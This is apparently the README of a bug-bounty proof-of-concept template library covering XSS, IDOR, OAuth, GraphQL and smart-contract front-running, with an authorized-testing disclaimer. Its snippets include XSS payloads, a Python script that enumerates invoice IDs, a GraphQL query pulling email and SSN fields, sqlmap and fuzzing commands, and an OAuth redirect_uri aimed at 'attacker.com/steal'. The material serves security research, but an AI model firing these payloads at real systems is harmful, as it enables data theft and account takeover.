# PoC Template Library for Bug Bounty Hunting

## 🎯 Overview

Production-quality Proof-of-Concept (PoC) templates for common vulnerability classes in bug bounty hunting. Each template includes:

- ✅ Clear vulnerability description
- ✅ Step-by-step exploitation guide  
- ✅ Working code examples
- ✅ Remediation recommendations
- ✅ CVSS scoring
- ✅ References to CVE/CWE/SWC standards

## 📁 Directory Structure

```
poc-templates/
├── xss/                    # Cross-Site Scripting
│   ├── reflected-xss-template.md
│   ├── stored-xss-template.md
│   ├── dom-xss-template.md
│   └── csp-bypass-template.md
│
├── idor/                   # Insecure Direct Object Reference
│   ├── sequential-id-template.md
│   └── uuid-bruteforce-template.md
│
├── oauth/                  # OAuth Misconfigurations
│   └── code-interception-template.md
│
├── api/                    # API Abuse Patterns
│   └── graphql-injection-template.md
│
├── smart-contracts/        # Blockchain Security
│   └── mev-frontrunning-template.md
│
└── README.md              # This file
```

## 🚀 Quick Start

### 1. Clone or Navigate to Templates
```bash
cd /home/x/GlassseyeOS/poc-templates/
```

### 2. Choose Your Vulnerability Class
```bash
ls -la xss/
ls -la idor/
ls -la oauth/
ls -la api/
ls -la smart-contracts/
```

### 3. Copy Template for Your Target
```bash
cp xss/reflected-xss-template.md ~/bounty-research/target-com-xss.md
```

### 4. Customize for Your Finding
- Replace `target.com` with actual target
- Fill in vulnerability-specific details
- Add your PoC code
- Include screenshots/evidence
- Calculate CVSS score

## 📚 Template Categories

### 🔥 Cross-Site Scripting (XSS)

#### Reflected XSS
**File:** `xss/reflected-xss-template.md`  
**Severity:** High (CVSS 7.1)  
**Use Cases:**
- Search parameters
- Error messages
- URL parameters immediately reflected

**Key Sections:**
- Context-specific payloads (HTML, JS, attribute)
- Filter bypass techniques
- Cookie theft examples
- Session hijacking PoCs

#### Stored XSS
**File:** `xss/stored-xss-template.md`  
**Severity:** Critical (CVSS 9.0)  
**Use Cases:**
- Comment sections
- Profile fields
- Forum posts
- Review submissions

**Key Features:**
- Persistent payload examples
- Self-propagating worm PoC
- Admin account compromise
- Mass impact scenarios

#### DOM-Based XSS
**File:** `xss/dom-xss-template.md`  
**Severity:** High (CVSS 7.4)  
**Use Cases:**
- Single-page applications (SPAs)
- JavaScript frameworks (React, Vue, Angular)
- Client-side routing

**Key Features:**
- Source-to-sink analysis
- jQuery exploitation
- AngularJS template injection
- postMessage exploitation

#### CSP Bypass
**File:** `xss/csp-bypass-template.md`  
**Severity:** High (CVSS 7.5)  
**Use Cases:**
- Applications with CSP headers
- JSONP endpoints on whitelisted domains
- AngularJS with unsafe directives

**Key Techniques:**
- JSONP endpoint abuse
- Base tag injection
- Nonce prediction
- Wildcard domain exploitation

### 🔐 Insecure Direct Object Reference (IDOR)

#### Sequential ID IDOR
**File:** `idor/sequential-id-template.md`  
**Severity:** High to Critical (CVSS 8.1)  
**Use Cases:**
- Invoice access
- User profiles
- Private messages
- Order details

**Key Features:**
- Python enumeration scripts
- Burp Intruder configurations
- Parallel processing examples
- Pattern detection algorithms

#### UUID/GUID Brute Force
**File:** `idor/uuid-bruteforce-template.md`  
**Severity:** High (CVSS 7.5)  
**Use Cases:**
- UUID v1 (time-based)
- Weak random number generation
- Predictable GUIDs

**Key Techniques:**
- UUID v1 prediction
- Time-based enumeration
- Statistical analysis for weak RNG
- Birthday attack calculations

### 🔑 OAuth Misconfigurations

#### Authorization Code Interception
**File:** `oauth/code-interception-template.md`  
**Severity:** Critical (CVSS 9.3)  
**Use Cases:**
- OAuth 2.0 implementations
- Social login features
- Third-party integrations

**Key Vulnerabilities:**
- Open redirect URI validation
- Missing state parameter (CSRF)
- PKCE bypass
- Scope escalation

**Includes:**
- Full attack automation scripts
- Flashbots protection bypass
- Account takeover scenarios

### 🌐 API Abuse Patterns

#### GraphQL Injection
**File:** `api/graphql-injection-template.md`  
**Severity:** High to Critical (CVSS 8.6)  
**Use Cases:**
- GraphQL APIs
- Introspection enabled
- Missing query complexity limits

**Key Attacks:**
- Introspection abuse
- Batch query attacks
- Nested query DoS
- IDOR via GraphQL
- SQL injection in resolvers

**Tools Included:**
- Full schema introspection
- Sensitive field discovery
- Automated IDOR enumeration
- Query complexity analysis

### ⛓️ Smart Contract Security

#### MEV Front-Running
**File:** `smart-contracts/mev-frontrunning-template.md`  
**Severity:** Critical (CVSS 9.1)  
**Use Cases:**
- DEX trading
- NFT mints
- DeFi protocols
- Unprotected initialize()

**Attack Types:**
- Sandwich attacks
- Initialize() front-running
- Oracle manipulation
- NFT mint sniping

**Advanced Features:**
- Mempool monitoring
- Flashbots bundle creation
- Multi-pool arbitrage
- Web3.py automation scripts

## 🛠️ Usage Guide

### For Reflected XSS

```bash
# 1. Identify reflection point
curl -v "https://target.com/search?q=UNIQUE_MARKER_12345"

# 2. Test basic payload
curl "https://target.com/search?q=<script>alert(1)</script>"

# 3. Bypass filters
curl "https://target.com/search?q=<img src=x onerror=alert(1)>"

# 4. Document in template
cp xss/reflected-xss-template.md ~/research/target-search-xss.md
```

### For IDOR Enumeration

```python
# Use template script
import requests

base_url = "https://target.com/api/invoice/"
headers = {"Authorization": "Bearer YOUR_TOKEN"}

for invoice_id in range(10000, 15000):
    r = requests.get(f"{base_url}{invoice_id}", headers=headers)
    if r.status_code == 200:
        print(f"[IDOR] Accessed: {invoice_id}")
```

### For GraphQL Testing

```bash
# 1. Test introspection
curl 'https://api.target.com/graphql' \
  -H 'Content-Type: application/json' \
  --data '{"query":"{ __schema { types { name } } }"}'

# 2. Find sensitive fields
# Use Python script from template

# 3. Test IDOR
curl 'https://api.target.com/graphql' \
  -H 'Content-Type: application/json' \
  --data '{"query":"{ user(id: 12345) { email ssn } }"}'
```

### For Smart Contract Auditing

```python
# Monitor mempool for MEV opportunities
from web3 import Web3

w3 = Web3(Web3.WebsocketProvider('wss://eth-mainnet.g.alchemy.com/v2/KEY'))

# Use scripts from mev-frontrunning-template.md
```

## 📊 CVSS Scoring Guide

### Severity Levels

| CVSS Score | Rating | Examples |
|------------|--------|----------|
| 9.0-10.0 | Critical | Stored XSS, OAuth code theft, MEV attacks |
| 7.0-8.9 | High | Reflected XSS, IDOR, GraphQL injection |
| 4.0-6.9 | Medium | Rate limit bypass, info disclosure |
| 0.1-3.9 | Low | Version disclosure, minor misconfigurations |

### Calculate Your Score

Use the CVSS 3.1 calculator:
https://www.first.org/cvss/calculator/3.1

**Common Vectors:**

- **XSS:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N` (7.1)
- **IDOR:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` (8.1)
- **GraphQL Injection:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L` (8.6)
- **MEV Front-Running:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` (9.1)

## 🎓 Best Practices

### Before Reporting

1. **Verify Impact**
   - Confirm unauthorized access
   - Test with multiple accounts
   - Document affected users/data

2. **Clean Up**
   - Remove test data
   - Delete test accounts
   - Clear malicious payloads

3. **Document Thoroughly**
   - Step-by-step reproduction
   - Screenshots/videos
   - Code snippets
   - Impact analysis

### Report Quality Checklist

- [ ] Clear, descriptive title
- [ ] Severity with CVSS score
- [ ] Vulnerability description
- [ ] Step-by-step reproduction
- [ ] Proof-of-concept code
- [ ] Impact assessment
- [ ] Remediation recommendations
- [ ] References (CWE/CVE/SWC)

### Responsible Disclosure

1. **Report to program first** - Never disclose publicly before fix
2. **Follow program rules** - Respect scope and safe harbor
3. **Give time for fix** - Typical: 90 days
4. **Be professional** - Clear communication
5. **No threats** - Ethical approach only

## 🔍 Research Workflow

### 1. Reconnaissance
```bash
# Subdomain enumeration
subfinder -d target.com -silent | httpx -silent

# Endpoint discovery
ffuf -u https://target.com/FUZZ -w wordlist.txt

# GraphQL introspection
graphqlmap -u https://api.target.com/graphql
```

### 2. Vulnerability Scanning
```bash
# XSS scanning
xsstrike -u "https://target.com/search?q=test"

# SQL injection
sqlmap -u "https://target.com/api?id=1" --batch

# Directory bruteforce
dirsearch -u https://target.com
```

### 3. Manual Testing
- Use templates for structured testing
- Document all findings
- Create working PoCs

### 4. Reporting
- Use report templates from this library
- Include impact analysis
- Provide remediation guidance

## 📖 Reference Materials

### Standards
- **CWE:** https://cwe.mitre.org/
- **CVSS:** https://www.first.org/cvss/
- **OWASP:** https://owasp.org/
- **SWC (Smart Contracts):** https://swcregistry.io/

### Tools
- **Burp Suite:** https://portswigger.net/burp
- **OWASP ZAP:** https://www.zaproxy.org/
- **Nuclei:** https://nuclei.projectdiscovery.io/
- **Web3.py:** https://web3py.readthedocs.io/

### Learning Resources
- **PortSwigger Academy:** https://portswigger.net/web-security
- **HackerOne Hacktivity:** https://hackerone.com/hacktivity
- **Bugcrowd University:** https://www.bugcrowd.com/hackers/bugcrowd-university/
- **OWASP Testing Guide:** https://owasp.org/www-project-web-security-testing-guide/

## 🤝 Contributing

This is a personal research library maintained for bug bounty hunting. Templates are continuously updated based on:

- Latest vulnerability trends
- HackerOne disclosed reports
- CVE publications
- Real-world findings

## ⚠️ Disclaimer

These templates are for **authorized security testing only**:

- ✅ Bug bounty programs
- ✅ Authorized penetration testing
- ✅ Your own applications
- ✅ Educational purposes (lab environments)

❌ **DO NOT USE FOR:**
- Unauthorized hacking
- Illegal activities
- Systems without permission
- Violating terms of service

**You are responsible for ensuring you have permission to test target systems.**

## 📊 Template Statistics

- **Total Templates:** 9 comprehensive PoC templates
- **Categories:** 5 (XSS, IDOR, OAuth, API, Smart Contracts)
- **Code Examples:** 50+ working scripts
- **Remediation Strategies:** 30+ secure coding patterns
- **References:** 40+ external resources

## 🚀 Quick Reference

### Most Common Vulnerabilities

1. **XSS** → Start with `xss/reflected-xss-template.md`
2. **IDOR** → Start with `idor/sequential-id-template.md`
3. **Auth Issues** → Check `oauth/code-interception-template.md`
4. **API Abuse** → Use `api/graphql-injection-template.md`
5. **Smart Contracts** → See `smart-contracts/mev-frontrunning-template.md`

### Top Payloads

```javascript
// XSS
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>

// IDOR
GET /api/user/12345
GET /api/invoice/AABBCCDD-UUID

// GraphQL
{ __schema { types { name } } }
{ user(id: 123) { email ssn } }

// OAuth
?redirect_uri=https://attacker.com/steal
?response_type=code&state=MISSING
```

---

**Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Maintained by:** Glasseye Security Research  
**License:** For authorized security testing only

**Happy (Ethical) Hacking! 🎯**
